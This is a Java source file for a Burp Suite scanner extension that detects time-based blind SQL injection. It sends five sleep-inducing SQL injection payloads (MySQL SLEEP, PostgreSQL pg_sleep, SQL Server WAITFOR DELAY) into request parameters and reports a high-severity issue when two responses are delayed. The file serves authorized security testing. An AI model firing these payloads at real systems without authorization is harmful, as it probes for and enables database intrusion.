package com.offensia.burp.checks;

import burp.api.montoya.core.ByteArray;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.scanner.AuditResult;
import burp.api.montoya.scanner.audit.insertionpoint.AuditInsertionPoint;
import burp.api.montoya.scanner.audit.issues.AuditIssue;
import burp.api.montoya.scanner.audit.issues.AuditIssueConfidence;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;
import burp.api.montoya.scanner.scancheck.ActiveScanCheck;

import java.util.List;

/** Time-based blind SQL injection: a conditional sleep delays the response, re-confirmed to avoid noise. */
public class TimeBasedSqliCheck implements ActiveScanCheck {
    private static final long DELAY_MS = 5000;
    private static final long THRESHOLD_MS = 4000;
    private static final long BASELINE_MAX_MS = 2500;

    @Override
    public String checkName() {
        return "OffensIA time-based blind SQL injection";
    }

    @Override
    public AuditResult doCheck(HttpRequestResponse baseRequestResponse, AuditInsertionPoint insertionPoint, Http http) {
        long baseline = timeSend(http, insertionPoint, insertionPoint.baseValue());
        if (baseline < 0 || baseline > BASELINE_MAX_MS) {
            return AuditResult.auditResult(List.of()); // too slow/erroring to time reliably
        }

        String base = insertionPoint.baseValue();
        List<String> payloads = List.of(
                base + "' AND SLEEP(5)-- -",
                base + "\" AND SLEEP(5)-- -",
                base + "' || pg_sleep(5)-- -",
                base + "'; WAITFOR DELAY '0:0:5'-- -",
                base + " AND SLEEP(5)");

        for (String payload : payloads) {
            long first = timeSend(http, insertionPoint, payload);
            if (first >= THRESHOLD_MS) {
                // Re-confirm to rule out a one-off slow response.
                long second = timeSend(http, insertionPoint, payload);
                if (second >= THRESHOLD_MS) {
                    HttpRequestResponse evidence =
                            http.sendRequest(insertionPoint.buildHttpRequestWithPayload(ByteArray.byteArray(payload)));
                    AuditIssue issue = AuditIssue.auditIssue(
                            "SQL injection (time-based blind) in " + insertionPoint.name(),
                            "A conditional sleep payload (`" + payload + "`) delayed the response to ~"
                                    + (first / 1000) + "s/" + (second / 1000) + "s versus a ~" + (baseline / 1000)
                                    + "s baseline, on two independent sends — confirming time-based blind SQL injection.",
                            "Use parameterised queries / prepared statements; never concatenate user input into SQL.",
                            baseRequestResponse.request().url(),
                            AuditIssueSeverity.HIGH, AuditIssueConfidence.FIRM,
                            "Confirmed SQL injection via a controllable response delay.", null,
                            AuditIssueSeverity.HIGH, evidence);
                    return AuditResult.auditResult(issue);
                }
            }
        }
        return AuditResult.auditResult(List.of());
    }

    private long timeSend(Http http, AuditInsertionPoint insertionPoint, String value) {
        try {
            long start = System.nanoTime();
            HttpRequestResponse rr = http.sendRequest(insertionPoint.buildHttpRequestWithPayload(ByteArray.byteArray(value)));
            long elapsed = (System.nanoTime() - start) / 1_000_000;
            return rr.response() == null ? -1 : elapsed;
        } catch (RuntimeException e) {
            return -1;
        }
    }
}
